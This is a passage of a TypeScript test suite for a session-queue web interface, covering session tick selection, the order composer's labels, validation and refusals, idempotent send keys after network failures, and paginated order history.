  // spec §9.1: live → the filled mark; not live (not reachable, ended, a resume not yet registered) → the hollow ring
  const marks = [
    { name: "a live session wears the filled mark", row: { state: "live" }, isLive: true },
    { name: "a session not reachable wears the ring", row: { state: "stale" }, isLive: false },
    { name: "an ended session wears the ring", row: { state: "exited", exitReason: "dead" }, isLive: false },
    { name: "a resume not yet registered wears the ring", row: { state: "exited", exitReason: "ended", markerSetAt: "2026-11-12T12:20:11.204Z" }, isLive: false },
  ];
  for (const row of marks) {
    test(`state mark: ${row.name}`, () => {
      const { tree } = renderRail({ isEndedShown: true, region: { status: "ready", data: { sessions: [buildSessionRow(row.row)], hasMore: false }, error: null, busy: false } });
      const [mark] = findNodes(railRowOf(tree, SESSION_ID), (node) => String(node.props?.className ?? "").startsWith("queue-rail-mark"));
      assert.deepEqual([String(mark?.props.className).split(" ").includes("is-live"), mark?.props["aria-hidden"]], [row.isLive, "true"]);
    });
  }

  test("every box of the rail shares one description of what a tick does", () => {
    const { tree } = renderRail({ isEndedShown: true });
    const hints = findNodes(tree, (node) => node.type === "input" && node.props.type === "checkbox").map((node) => String(node.props["aria-describedby"]).split(" ").at(-1));
    const [hint] = findNodes(tree, (node) => node.props?.id === hints[0]);
    assert.ok(hints.length === 3 && hints.every((id) => id === hints[0]), String(hints));
    assert.equal(collectText(hint as RenderedNode), "Ticked sessions filter the list and receive the next order. None ticked shows every session; no order can be sent.");
  });

  test("ticking a row calls the toggle with that row's id", () => {
    const toggled: unknown[] = [];
    const { tree } = renderRail({ isEndedShown: true, toggle: (id: string) => toggled.push(id) });
    const [box] = findNodes(railRowOf(tree, ENDED_ID), (node) => node.type === "input" && node.props.type === "checkbox");
    (box?.props.onChange as () => void)();
    assert.deepEqual(toggled, [ENDED_ID]);
  });

  test("ticking adds a row and ticking it again removes it, keeping the other ticks", () => {
    assert.deepEqual(call("putToggledIdQ", [SESSION_ID], ENDED_ID), [SESSION_ID, ENDED_ID]);
    assert.deepEqual(call("putToggledIdQ", [SESSION_ID, ENDED_ID], SESSION_ID), [ENDED_ID]);
  });

  test("the waiting count is the row's count atom in the tag fill, never solid, and a session with nothing waiting shows none", () => {
    const rows = [buildSessionRow({ count: { awaiting: 5, inDelivery: 0 } }), buildSessionRow({ id: ENDED_ID, name: "harbor", count: { awaiting: 0, inDelivery: 0 } })];
    const { tree } = renderRail({ region: { status: "ready", data: { sessions: rows, hasMore: false }, error: null, busy: false } });
    const counts = (id: string) => findNodes(railRowOf(tree, id), (node) => node.props?.atom === "Badge").map((node) => `${node.props.role} ${node.props.fill} ${collectText(node)}`);
    assert.deepEqual([counts(SESSION_ID), counts(ENDED_ID)], [["count tag 5"], []]);
  });
});

describe("the ticks as the one selection", () => {
  const harbor = buildSession({ id: "a1", name: "harbor" });
  const meadow = buildSession({ id: "b2", name: "meadow" });
  const atrium = buildSession({ id: "c3", name: "atrium" });
  const items = [buildItem({ id: 1, session: harbor }), buildItem({ id: 2, session: meadow }), buildItem({ id: 3, session: atrium })];
  // spec §9.1: the ticked sessions are the list's scope; nothing ticked → every session's items
  const scopes = [
    { name: "nothing ticked shows every session's items", ids: [], expected: [1, 2, 3] },
    { name: "two ticked show theirs and leave a third session's out", ids: ["a1", "b2"], expected: [1, 2] },
  ];
  for (const row of scopes) {
    test(`the list's scope: ${row.name}`, () => {
      assert.deepEqual(call<Array<{ id: number }>>("getVisibleItemsQ", items, { profile: "" }, row.ids).map((item) => item.id), row.expected);
    });
  }

  // spec §9.9 Part 1: a relay is in scope while either end is ticked — the sender matched by its id prefix, the page holding no sender id
  const SENDER_ID = "9d2f4c10-6a1e-4b2d-8c3f-1e7a5b9d0c22";
  const relayEnds = {
    meadow: buildSession({ id: "7be210c4-3f5a-4e8b-9d1c-6a2f0e4b8d71", name: "meadow", profileLabel: "personal" }),
    lumen: buildSession({ id: "41aa0b7e-8c2d-4f6a-b3e9-5d1c7a0f2e94", name: "lumen", profileLabel: "personal" }),
    atrium: buildSession({ id: "5c0e91aa-2b7f-4d3e-a8c6-0f9e1d4b7a53", name: "atrium", profileLabel: "personal" }),
  };
  const relaySender = withSenderKey({ sessionIdPrefix: SENDER_ID.slice(0, 8), profileLabel: "work", selfDeclaredName: "harbor", cwdTail: "git/harbor" });
  const relayCopy = (id: number, session: unknown) => buildItem({
    id, kind: "relay", status: "answered", options: [], sendId: "relay-send-7", session,
    relay: { hop: 0, parent: null, sender: relaySender, fetchedAt: null, redaction: null, lapsedAt: null },
  });
  const relayItems = [buildItem({ id: 1, session: relayEnds.atrium }), relayCopy(412, relayEnds.meadow), relayCopy(413, relayEnds.lumen)];
  const relayScopes = [
    { name: "nothing ticked lists the relay", ids: [], filter: "", expected: [1, 412, 413] },
    { name: "the sender ticked alone lists the relay with every copy", ids: [SENDER_ID], filter: "", expected: [412, 413] },
    { name: "one recipient ticked lists the relay with every copy", ids: [relayEnds.lumen.id], filter: "", expected: [412, 413] },
    { name: "only a third session ticked leaves the relay out", ids: [relayEnds.atrium.id], filter: "", expected: [1] },
    { name: "the sender's account lists the relay its recipients' account would", ids: [], filter: "work", expected: [412, 413] },
  ];
  for (const row of relayScopes) {
    test(`a relay in the list's scope: ${row.name}`, () => {
      assert.deepEqual(call<Array<{ id: number }>>("getVisibleItemsQ", relayItems, { profile: row.filter }, row.ids).map((item) => item.id), row.expected);
    });
  }

  test("a relay with its sender and a recipient ticked is one row", () => {
    const groups = call<Array<{ rows: Array<{ id: number; copies: unknown[] }> }>>("getListGroupsQ", relayItems, { done: { items: [], nextCursor: null }, relays: { items: [], refusals: [], nextCursor: null } }, { profile: "" }, [SENDER_ID, relayEnds.meadow.id]);
    assert.deepEqual(groups.flatMap((group) => group.rows).map((row) => [row.id, row.copies.length]), [[412, 2]]);
  });

  const rails = [buildSessionRow({ id: "a1", name: "harbor" }), buildSessionRow({ id: "b2", name: "meadow" })];
  const titles = [
    { name: "nothing ticked reads All sessions", ids: [], title: "All sessions" },
    { name: "one tick names its session", ids: ["b2"], title: "meadow" },
    { name: "several ticks name them all in tick order", ids: ["b2", "a1"], title: "meadow, harbor" },
  ];
  for (const row of titles) test(`the list's head: ${row.name}`, () => assert.equal(call("getScopeTitleQ", rails, row.ids), row.title));

  test("no rail row and no band is aria-current, whatever is ticked", () => {
    const { tree } = renderRail({ selectedIds: [SESSION_ID] });
    assert.equal(findNodes(tree, (node) => node.props?.["aria-current"] !== undefined).length, 0);
  });

  // master box (spec §9.1): nothing ticked → every live session that takes a message; anything ticked → every tick cleared, an ended one's too
  const live = buildSessionRow({ id: "d4", name: "quartz" });
  const masterRows = [...SESSION_ROWS, live];
  const masters = [
    { name: "none ticked ticks every live session", ids: [], next: [SESSION_ID, "d4"], state: "none" },
    { name: "an ended tick alone clears", ids: [ENDED_ID], next: [], state: "some" },
    { name: "some live ticked clears every tick", ids: [SESSION_ID, ENDED_ID], next: [], state: "some" },
    { name: "every live session ticked clears them all", ids: [SESSION_ID, "d4"], next: [], state: "all" },
  ];
  for (const row of masters) {
    test(`the master box: ${row.name}`, () => {
      assert.equal(call("getMasterTickQ", row.ids, masterRows), row.state);
      assert.deepEqual(call("putMasterTickQ", row.ids, masterRows), row.next);
    });
  }

  test("the master box is named for every live session, and absent while no session takes a message", () => {
    const masterOf = (rows: unknown[]) => findNodes(renderRail({ region: { status: "ready", data: { sessions: rows, hasMore: false }, error: null, busy: false } }).tree, (node) => node.props?.["aria-label"] === "Select all live sessions").length;
    assert.deepEqual([masterOf(SESSION_ROWS), masterOf([SESSION_ROWS[2]])], [1, 0]);
  });

  // spec §9.1 → In the address: a tick on a session that no longer takes a message is dropped and said in the status line
  const dropped = [
    { name: "one", ids: [SESSION_ID, REPLACED_ID], line: "⚠ nightly-docs-sweep no longer takes orders and was unticked." },
    { name: "none", ids: [SESSION_ID], line: null },
  ];
  for (const row of dropped) test(`a dropped tick's status line: ${row.name}`, () => assert.equal(call("getDroppedNoteQ", row.ids, SESSION_ROWS), row.line));

  // spec §9.2: the recipients changed under a draft → the note says so once
  const changes = [
    { name: "to two sessions", names: ["harbor", "meadow"], note: "Recipients changed: now harbor and meadow." },
    { name: "to none", names: [], note: "No session ticked now: this order has no recipient." },
  ];
  for (const row of changes) test(`the recipients-changed note: ${row.name}`, () => assert.equal(call("getRecipientsNoteQ", row.names), row.note));

  test("the master box shows the mixed state while only some live sessions are ticked", () => {
    const rows = [buildSessionRow(), buildSessionRow({ id: ENDED_ID, state: "live" })];
    assert.equal(call("getMasterTickQ", [SESSION_ID], rows), "some");
  });

  test("the session ticks round-trip through the hash", async () => {
    const location = { hash: "#queue?to=a1,b2&item=7" };
    const module = (await loadScreenModule(QUEUE_SRC, { URLSearchParams, window: { UI: uiStub(), location, history: { replaceState: (_s: unknown, _t: string, url: string) => { location.hash = url; } } } })) as ScreenModule;
    assert.deepEqual(getPlain((module.getTicksFromHashQ as () => unknown)()), ["a1", "b2"]);
    (module.setHashStateQ as (patch: unknown) => void)({ to: "" });
    assert.deepEqual(getPlain((module.getTicksFromHashQ as () => unknown)()), []);
  });
});

// the rows are the live sessions and the Ended band counts the rest → the head repeats no count, read or not
describe("the rail head", () => {
  const headSub = (region: unknown) => {
    const { queue } = buildQueue({ sessions: buildSessions({ region }) });
    const tree = render("SessionsRegionQ", { queue: withList(queue, []) });
    return findNodes(tree, (node) => node.props?.atom === "Card")[0]?.props.sub;
  };
  const rows = [
    { name: "a first read in flight", region: { status: "loading", data: null, error: null, busy: true } },
    { name: "a failed first read", region: { status: "error", data: null, error: { message: "down" }, busy: false } },
    { name: "a read rail", region: { status: "ready", data: { sessions: SESSION_ROWS, hasMore: false }, error: null, busy: false } },
  ];
  for (const row of rows) test(`the head states no count: ${row.name}`, () => assert.equal(headSub(row.region), undefined));

  test("the Ended band still counts the ended rows", () => {
    const { queue } = buildQueue({ sessions: buildSessions({ region: { status: "ready", data: { sessions: SESSION_ROWS, hasMore: false }, error: null, busy: false } }) });
    const tree = renderCard("SessionsRegionQ", { queue: withList(queue, []) });
    const ended = SESSION_ROWS.filter((row) => row.state === "exited").length;
    assert.equal(findNodes(tree, (node) => node.props?.atom === "DisclosureButton" && node.props.label === `${ended} ended`).length, 1);
  });
});

describe("the rail foot", () => {
  const foot = (hasMore: boolean) => {
    const { queue } = buildQueue({ sessions: buildSessions({ region: { status: "ready", data: { sessions: SESSION_ROWS, hasMore }, error: null, busy: false } }) });
    return renderCard("SessionsRegionQ", { queue: withList(queue, []) });
  };

  const rows = [
    { name: "a cut read says how many rows it holds", hasMore: true, expected: true },
    { name: "a whole read says nothing", hasMore: false, expected: false },
  ];
  for (const row of rows) test(`the foot: ${row.name}`, () => assert.equal(collectText(foot(row.hasMore)).includes(`Showing the ${SESSION_ROWS.length} most recent`), row.expected));
});

describe("order composer", () => {
  const shown = SESSION_ROWS;
  // one tick set → list scope, thread and recipients agree: a ticked ended row stays a recipient while its band is folded
  test("the targets are every ticked row that takes a message, an ended one included, never a replaced row", () => {
    const ticked = [SESSION_ID, ENDED_ID, REPLACED_ID];
    assert.deepEqual(call("getSendTargetsQ", shown, ticked), { ids: [SESSION_ID, ENDED_ID], names: ["nightly-docs-sweep", "atrium-hooks"], endedCount: 1 });
  });

  // spec §9.2 → Foot: the send button names who the order goes to
  const labels = [
    { name: "no tick", targets: { ids: [], names: [], endedCount: 0 }, label: "Send order", words: "" },
    { name: "one target names it", targets: { ids: [SESSION_ID], names: ["harbor"], endedCount: 0 }, label: "Send to harbor", words: "" },
    { name: "several targets count them", targets: { ids: [SESSION_ID, ENDED_ID], names: ["harbor", "meadow"], endedCount: 0 }, label: "Send to 2 sessions", words: "" },
    { name: "an ended target among them", targets: { ids: [SESSION_ID, ENDED_ID], names: ["harbor", "meadow"], endedCount: 1 }, label: "Send to 2 sessions · resumes 1 ended", words: "resumes 1 ended" },
  ];
  // the glyph carries the whole label as its name and title; what the press resumes is never left to them
  for (const row of labels) {
    test(`the order send is its glyph, named and titled by the whole label, only the resume count in words: ${row.name}`, () => {
      const tree = render("OrderComposerQ", { queue: buildQueue().queue, targets: row.targets, box: { text: "rebase", shots: [], isBusy: false, error: null }, tray: null });
      const [send] = findNodes(byClass(tree, "queue-compose-buttons")[0] as RenderedNode, (node) => node.type === "button");
      const glyphs = findNodes(send as RenderedNode, (node) => node.props?.atom === "Icon").map((node) => node.props.name);
      assert.deepEqual([send?.props["aria-label"], send?.props.title, flat(send as RenderedNode), glyphs], [row.label, row.label, row.words, ["send"]]);
    });
  }

  test("a pressed send says it is on its way in words, and is named by them", () => {
    const tree = render("SheetFootQ", { item: buildItem(), draft: { code: "R1" }, queue: buildQueue().queue, isBusy: true, error: null });
    const [send] = buttonLabelled(tree, "Sending…");
    assert.deepEqual([flat(send as RenderedNode), send?.props["aria-busy"], buttonLabelled(tree, "Send answer").length], ["Sending…", true, 0]);
  });

  const MAX_TARGETS = vm.runInContext("MESSAGE_Q.MAX_TARGETS", screen) as number;
  const targetsOf = (count: number) => ({ ids: Array.from({ length: count }, () => randomUUID()), names: Array.from({ length: count }, (_v, index) => `s${index}`), endedCount: 0 });
  // spec §9.2 → Foot: a press with something missing says what, and focus goes to the control that fixes it
  const invalids = [
    { name: "no session ticked", targets: targetsOf(0), text: "rebase on main", invalid: { message: "Tick at least one session in the rail.", focus: "rail" } },
    { name: "blank text", targets: targetsOf(1), text: " \n\t ", invalid: { message: "Write the order, then send.", focus: "box" } },
    { name: "more targets than one send takes", targets: targetsOf(MAX_TARGETS + 3), text: "rebase on main", invalid: { message: `Up to ${MAX_TARGETS} sessions per order: untick 3.`, focus: "rail" } },
    { name: "the cap itself", targets: targetsOf(MAX_TARGETS), text: "rebase on main", invalid: null },
  ];
  for (const row of invalids) test(`a send press: ${row.name}`, () => assert.deepEqual(call("getOrderInvalidQ", row.targets, row.text), row.invalid));

  // spec §4.5 → the Orders composer sends a new order to the ticked sessions; it never answers or closes a report
  test("the Orders composer sends the typed order to the ticked sessions and no item action", () => {
    const { queue, calls } = buildQueue({ orders: buildOrders({ composer: { text: "typed order", isBusy: false, error: null }, send: (...args: unknown[]) => calls.push(["orderSend", ...args]) }) });
    const listed = withList(queue, []);
    const box = call("getOrderBoxQ", listed);
    const targets = { ids: [SESSION_ID], names: ["atrium"], endedCount: 0 };
    const tree = render("OrderComposerQ", { queue: listed, targets, box, tray: call("getTrayQ", { fieldId: "queue-order-text", box }) });
    assert.equal(collectText(tree).includes("Re:"), false);
    const [send] = findNodes(tree, (node) => node.type === "button" && String(node.props.className).includes("primary"));
    (send?.props.onClick as () => void)();
    assert.deepEqual(getPlain(calls.filter((one) => ["settle", "orderSend"].includes(String(one[0])))).map((one) => (one as unknown[]).slice(0, 2)), [["orderSend", { sessionIds: [SESSION_ID], text: "typed order" }]]);
  });

  // spec §10 → Rail "no session takes a message": the note says so; no hint to tick one, and no line repeating the send button's recipients
  const notes = [
    { name: "none ticked", count: 0, rows: [buildSessionRow()], note: null },
    { name: "none ticked before the rail loads", count: 0, rows: null, note: null },
    { name: "no session takes a message", count: 0, rows: [buildSessionRow({ isSelectable: false }), buildSessionRow({ id: REPLACED_ID, state: "exited", exitReason: "replaced", isSelectable: false })], note: "No session can take an order right now." },
    { name: "one ticked", count: 1, rows: [buildSessionRow()], note: null },
    { name: "several ticked", count: 2, rows: [buildSessionRow()], note: null },
  ];
  for (const row of notes) test(`the note at rest: ${row.name}`, () => assert.equal(call("getOrderNoteQ", targetsOf(row.count), row.rows), row.note));

  test("the Orders view with nothing ticked says there are no orders, over one sentence on what fills it", () => {
    const [empty] = findNodes(render("ThreadEmptyQ", { names: [] }), (node) => node.props?.atom === "EmptyState");
    assert.deepEqual([empty?.props.message, empty?.props.hint], ["No orders yet", "An order appears here once you send one."]);
  });

  // spec §9.2 → Note at rest: where the owner decides whether to send, the note says what follows for a ticked session that does not listen
  const deaf = (id: string, name: string) => buildSessionRow({ id, name, isWaiting: false });
  const deafNotes = [
    { name: "one ticked, next turn", rows: [deaf(SESSION_ID, "meadow")], ids: [SESSION_ID], note: "meadow gets this at its next turn. Restart it to deliver now." },
    { name: "several ticked, one next turn", rows: [deaf(SESSION_ID, "meadow"), buildSessionRow({ id: OTHER_RAIL_ID, name: "harbor" })], ids: [SESSION_ID, OTHER_RAIL_ID], note: "meadow waits for its next turn. Restart it to deliver now." },
    { name: "several ticked, two next turn", rows: [deaf(SESSION_ID, "meadow"), deaf(OTHER_RAIL_ID, "harbor")], ids: [SESSION_ID, OTHER_RAIL_ID], note: "meadow and harbor wait for their next turn. Restart them to deliver now." },
    { name: "an unticked session that does not listen is not named", rows: [buildSessionRow({ name: "meadow" }), deaf(OTHER_RAIL_ID, "harbor")], ids: [SESSION_ID], note: null },
    { name: "an ended session is resumed, so it is not named", rows: [buildSessionRow({ name: "meadow", state: "exited", exitReason: "ended", isWaiting: false })], ids: [SESSION_ID], note: null },
  ];
  for (const row of deafNotes) {
    test(`the note at rest: ${row.name}`, () => {
      const names = row.ids.map((id) => row.rows.find((one) => one.id === id)?.name);
      assert.equal(call("getOrderNoteQ", { ids: row.ids, names, endedCount: 0 }, row.rows), row.note);
    });
  }

  test("the page's per-send target cap is the send route's: the cap passes and one more is refused", () => {
    const text = "rebase on main";
    const ids = (count: number) => Array.from({ length: count }, () => randomUUID());
    assert.equal(messageBodySchema.safeParse({ sessionIds: ids(MAX_TARGETS), text }).success, true);
    assert.equal(messageBodySchema.safeParse({ sessionIds: ids(MAX_TARGETS + 1), text }).success, false);
  });
});

// spec §4.5 → two composers on one screen: the sheet's label names the item, the Orders label the people
describe("the two composers told apart", () => {
  const labels = [
    { name: "a decision's box is about the decision", item: buildItem({ id: 3 }), label: "Your own answer or a note on this decision (optional)" },
    { name: "a report's box is an order on the report, to its session", item: buildItem({ id: 5, kind: "report", options: [], session: buildSession({ name: "meadow" }) }), label: "Order to meadow on this report (optional)" },
  ];
  for (const row of labels) {
    test(`the sheet's label: ${row.name}`, () => {
      const [label] = findNodes(renderSheet({ item: row.item, queue: buildQueue().queue }), (node) => node.type === "label" && String(node.props.className).includes("field-label"));
      assert.equal(getLineText(label as RenderedNode), row.label);
    });
  }
});

describe("an order send's answer", () => {
  const run = async (status: number, answer: unknown) => {
    const posts: Array<{ url: string; body: unknown }> = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      fetch: async (url: string, init: { body: string }) => {
        posts.push({ url, body: JSON.parse(init.body) });
        return { status, json: async () => answer };
      },
    })) as ScreenModule;
    let composer: Record<string, unknown> = { text: "rebase on main", isBusy: false, error: null };
    const statuses: unknown[] = [];
    const counts = { sent: 0, refused: 0 };
    const isDone = await (module.sendMessageQ as (deps: unknown) => Promise<boolean>)({
      body: { sessionIds: [SESSION_ID, ENDED_ID], text: "rebase on main" },
      names: ["harbor", "meadow"],
      setComposer: (next: (prev: Record<string, unknown>) => Record<string, unknown>) => { composer = next(composer); },
      setStatus: (next: unknown) => statuses.push(next),
      onSent: () => { counts.sent += 1; },
      onRefused: () => { counts.refused += 1; },
    });
    return { isDone, posts: getPlain(posts), composer: getPlain(composer), statuses: getPlain(statuses), sent: counts.sent, refused: counts.refused };
  };

  // spec §9.3 → After sending: the ticks stay, so the next line goes to the same sessions; the list's status line names them
  test("a taken send posts every ticked id with the text, empties the box, says who it went to and re-reads", async () => {
    const result = await run(201, { items: [{ id: 81, sessionId: SESSION_ID }, { id: 82, sessionId: ENDED_ID }] });
    // the send key has its own rule ("an order's send key")
    const posts = result.posts.map(({ url, body }) => { const { sendKey: _sendKey, ...order } = body as Record<string, unknown>; return { url, body: order }; });
    assert.deepEqual(posts, [{ url: "/api/queue/owner/messages/send", body: { sessionIds: [SESSION_ID, ENDED_ID], text: "rebase on main" } }]);
    assert.equal(result.isDone, true);
    assert.deepEqual(result.composer, { text: "", isBusy: false, error: null });
    assert.deepEqual(result.statuses, [{ text: "✓ Order sent to harbor and meadow", orderId: 81 }]);
    assert.deepEqual([result.sent, result.refused], [1, 0]);
  });

  const refusals = [
    { name: "a replaced target names the server's reason", status: 409, answer: { error: "session_replaced", reason: "a replaced session takes no message" }, error: "Refused: a replaced session takes no message." },
    { name: "an unknown target names the server's reason", status: 404, answer: { error: "unknown_session", reason: "every target must be a registered session" }, error: "Refused: every target must be a registered session." },
    { name: "a refusal with no reason shows fixed copy", status: 403, answer: { error: "forbidden" }, error: "The monitor refused this order. Try again." },
  ];
  // spec §4.4: a refused send is followed by a read at once
  for (const row of refusals) {
    test(`a refused send keeps the text and re-reads the page: ${row.name}`, async () => {
      const result = await run(row.status, row.answer);
      assert.equal(result.isDone, false);
      assert.deepEqual(result.composer, { text: "rebase on main", isBusy: false, error: row.error });
      assert.deepEqual([result.statuses, result.sent, result.refused], [[], 0, 1]);
    });
  }

  test("a send during an outage gives the page's outage step", async () => {
    const result = await run(503, { error: "database_unavailable" });
    assert.equal(result.composer.error, call("getActionErrorQ", { status: 503, data: { error: "database_unavailable" } }));
  });

  const sentLines = [
    { name: "one session", names: ["harbor"], line: "✓ Order sent to harbor" },
    { name: "three sessions", names: ["harbor", "meadow", "atrium"], line: "✓ Order sent to harbor, meadow and atrium" },
  ];
  for (const row of sentLines) test(`the sent line names every recipient: ${row.name}`, () => assert.equal(call("getOrderSentStatusQ", row.names), row.line));
});

// one composed order → one key: a re-send after a cut or an unreadable answer meets the order that landed, never makes a second
describe("an order's send key", () => {
  const order = { sessionIds: [SESSION_ID], text: "rebase on main" };
  const cut = async () => { throw new TypeError("Failed to fetch"); };
  const brokenBody = async () => ({ status: 201, json: async () => { throw new SyntaxError("Unexpected end of JSON input"); } });
  const answer = (status: number, body: unknown) => async () => ({ status, json: async () => body });
  const taken = answer(201, { sendId: "8f14e45f-ceea-4e7a-9a5b-2c1d0e3f4a5b", items: [{ id: 81, sessionId: SESSION_ID }] });
  const storedShot = { key: "s0", name: "shot-1.png", bytes: 1258291, status: "stored", id: "0b6f3c1e-7a2d-4e8b-9c5f-1d2e3f4a5b6c" };
  // the Orders hook kept across sends; each POST takes the next answer → every POST's key and the composer's line after the last send
  const runSends = async (answers: Array<() => Promise<unknown>>, sends: Array<{ body: unknown; shots?: unknown[] }>) => {
    const keys: unknown[] = [];
    const stateful = createStatefulReact();
    const module = (await loadScreenModule(QUEUE_SRC, {
      React: stateful.react, URLSearchParams, window: { UI: uiStub(), location: { hash: "#queue" }, history: { replaceState: () => undefined } },
      fetch: async (_url: string, init?: { method?: string; body?: string }) => {
        if (init?.method !== "POST") return { status: 200, json: async () => ({ items: [], nextCursor: null }) };
        keys.push(JSON.parse(String(init.body)).sendKey);
        return (answers[keys.length - 1] as () => Promise<unknown>)();
      },
    })) as ScreenModule;
    const useOrders = module.useOrdersQ as (deps: unknown) => { send: (body: unknown, names: string[], shots: unknown[]) => Promise<boolean>; composer: { error: string | null } };
    const deps = { selectedIds: [SESSION_ID], sendAction: () => undefined, setStatus: () => undefined, reload: () => undefined };
    const render = () => { stateful.resetCursor(); const orders = useOrders(deps); stateful.flushEffects(); return orders; };
    const orders = render();
    for (const send of sends) await orders.send(send.body, ["harbor"], send.shots ?? []);
    await new Promise((resolve) => setImmediate(resolve));
    return { keys, line: render().composer.error };
  };

  const cuts = [{ name: "the request never answered", fetch: cut }, { name: "a 2xx answer whose body broke off", fetch: brokenBody }];
  for (const row of cuts) {
    test(`a second send of the same order after a cut carries the first send's key: ${row.name}`, async () => {
      const { keys } = await runSends([row.fetch, taken], [{ body: order }, { body: order }]);
      assert.match(String(keys[0]), /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/);
      assert.deepEqual(keys, [keys[0], keys[0]]);
    });
  }

  const changes = [
    { name: "the text changed", second: { body: { ...order, text: "rebase on main, then push" } } },
    { name: "the ticks changed", second: { body: { ...order, sessionIds: [SESSION_ID, ENDED_ID] } } },
    { name: "an image joined the order", second: { body: order, shots: [storedShot] } },
  ];
  for (const row of changes) {
    test(`a send after a cut of an order since changed carries a new key: ${row.name}`, async () => {
      const { keys } = await runSends([cut, taken], [{ body: order }, row.second]);
      assert.equal(keys.length, 2);
      assert.notEqual(keys[1], keys[0]);
    });
  }

  test("a taken send drops its key, so the next order of the same words is a new order", async () => {
    const { keys } = await runSends([taken, taken], [{ body: order }, { body: order }]);
    assert.equal(keys.length, 2);
    assert.notEqual(keys[1], keys[0]);
  });

  const reused = answer(409, { error: "send_key_reused", reason: "this send key names another order" });
  test("a key the server holds for another order shows the server's refusal in the composer", async () => {
    const { line } = await runSends([cut, reused], [{ body: order }, { body: order }]);
    assert.equal(line, "Refused: this send key names another order.");
  });

  test("the send after a key the server holds for another order carries a new key", async () => {
    const { keys } = await runSends([cut, reused, taken], [{ body: order }, { body: order }, { body: order }]);
    assert.equal(keys[1], keys[0]);
    assert.notEqual(keys[2], keys[1]);
  });

  const expired = answer(409, { error: "send_key_expired", reason: "this send key names an order sent more than 24 hours ago" });
  test("a key whose order is past the replay window shows the server's refusal in the composer", async () => {
    const { line } = await runSends([cut, expired], [{ body: order }, { body: order }]);
    assert.equal(line, "Refused: this send key names an order sent more than 24 hours ago.");
  });

  test("the send after a key past the replay window carries a new key", async () => {
    const { keys } = await runSends([cut, expired, taken], [{ body: order }, { body: order }, { body: order }]);
    assert.equal(keys[1], keys[0]);
    assert.notEqual(keys[2], keys[1]);
  });
});

describe("Orders", () => {
  const OTHER_ID = "3d8a51c2-7e04-4b19-a6c3-5f2e9d0b8a17";
  const named = (name: string, id = SESSION_ID) => buildSession({ id, name });
  const copy = (overrides: Record<string, unknown>) => buildItem({ kind: "message", status: "answered", options: [], answeredAt: "2026-11-12T12:26:04.118Z", ...overrides });

  // spec §3.1 → three panes always: nothing is put away for Orders, and nothing opens or closes it
  test("the desk holds Orders beside the middle pane at rest, with nothing put away and no mode", () => {
    const tree = render("QueueDeskQ", { queue: withList(buildQueue().queue, [buildItem({ id: 1 })]) });
    const [desk] = findNodes(tree, (node) => typeof node.props?.className === "string" && node.props.className.startsWith("queue-desk"));
    assert.equal(desk?.props.className, "queue-desk");
    assert.equal(findNodes(tree, (node) => node.props?.hidden === true && node.type === "div" && node.props.className !== "queue-list-slot").length, 0);
    assert.equal(findNodes(tree, (node) => node.type === "OrdersViewQ").length, 1);
  });

  const heads = [
    { name: "nothing ticked → to every session", ids: [], sub: "to every session" },
    { name: "the ticked sessions by name", ids: [SESSION_ID, ENDED_ID], sub: "to nightly-docs-sweep, atrium-hooks" },
  ];
  for (const row of heads) {
    test(`the Orders head names whose orders the thread holds, with no Close and no Clear: ${row.name}`, () => {
      const tree = renderOrders({}, { selectedIds: row.ids, isEndedShown: true });
      const [card] = findNodes(tree, (node) => node.props?.atom === "Card");
      assert.equal(collectText(renderScreen(card?.props.sub) as RenderedNode), row.sub);
      assert.deepEqual(["Close", "Clear", "New order"].map((label) => buttonLabelled(tree, label).length), [0, 0, 0]);
    });
  }

  test("the history read asks for the ticked sessions' orders a page at a time, and Show earlier continues from the cursor", async () => {
    const urls: string[] = [];
    const pages = [
      { items: [copy({ id: 90, sendId: "s2" }), copy({ id: 70, sendId: "s1" })], nextCursor: "1762950364118000:70" },
      { items: [copy({ id: 70, sendId: "s1" }), copy({ id: 40, sendId: "s0" })], nextCursor: null },
    ];
    const module = (await loadScreenModule(QUEUE_SRC, {
      URLSearchParams,
      window: { UI: uiStub() },
      fetch: async (url: string) => {
        urls.push(url);
        return { status: 200, json: async () => pages[urls.length - 1] };
      },
    })) as ScreenModule;
    let thread: { items: Array<{ id: number }>; nextCursor: string | null } = { items: [], nextCursor: null };
    const setThread = (next: (prev: unknown) => typeof thread) => { thread = next(thread); };
    await (module.getThreadQ as (deps: unknown) => Promise<void>)({ ids: [SESSION_ID, OTHER_ID], before: null, setThread });
    await (module.getThreadQ as (deps: unknown) => Promise<void>)({ ids: [SESSION_ID, OTHER_ID], before: thread.nextCursor, setThread });
    const queries = urls.map((url) => Object.fromEntries(new URL(url, "http://monitor").searchParams));
    assert.deepEqual(urls.map((url) => url.split("?")[0]), ["/api/queue/owner/orders", "/api/queue/owner/orders"]);
    assert.deepEqual(queries, [{ limit: "30", sessionIds: `${SESSION_ID},${OTHER_ID}` }, { limit: "30", sessionIds: `${SESSION_ID},${OTHER_ID}`, before: "1762950364118000:70" }]);
    assert.deepEqual(getPlain(thread.items).map((item) => item.id), [90, 70, 40], "a copy on both pages is kept once");
  });

  // spec §4.4: an arrival never moves the thread → the page's own re-read keeps every loaded order, the oldest one at the top included
  test("an arrival keeps every loaded order: the re-read updates the orders it covers and keeps the ones it pushed past its end", async () => {
    const answer = { items: [copy({ id: 95, sendId: "s3" }), copy({ id: 90, sendId: "s2" }), copy({ id: 70, sendId: "s1", status: "delivered" })], nextCursor: "1762950364118000:70" };
    const module = (await loadScreenModule(QUEUE_SRC, { URLSearchParams, window: { UI: uiStub() }, fetch: async () => ({ status: 200, json: async () => answer }) })) as ScreenModule;
    let thread = { status: "ready", items: [copy({ id: 90, sendId: "s2" }), copy({ id: 70, sendId: "s1" }), copy({ id: 40, sendId: "s0" })], nextCursor: "1762950364118000:40", error: null };
    const setThread = (next: (prev: typeof thread) => typeof thread) => { thread = next(thread); };
    await (module.getThreadQ as (deps: unknown) => Promise<void>)({ ids: [SESSION_ID], before: null, setThread, isQuiet: true });
    const items = getPlain(thread.items) as Array<{ id: number; status: string }>;
    assert.deepEqual([items.map((item) => [item.id, item.status]), thread.nextCursor], [[[95, "answered"], [90, "answered"], [70, "delivered"], [40, "answered"]], "1762950364118000:40"]);
  });

  // a page cap past the server's → every re-read of a long thread is refused and the thread stops updating
  test("the page's history sizes are the server's: its page is the default, and its cap passes where one more does not", () => {
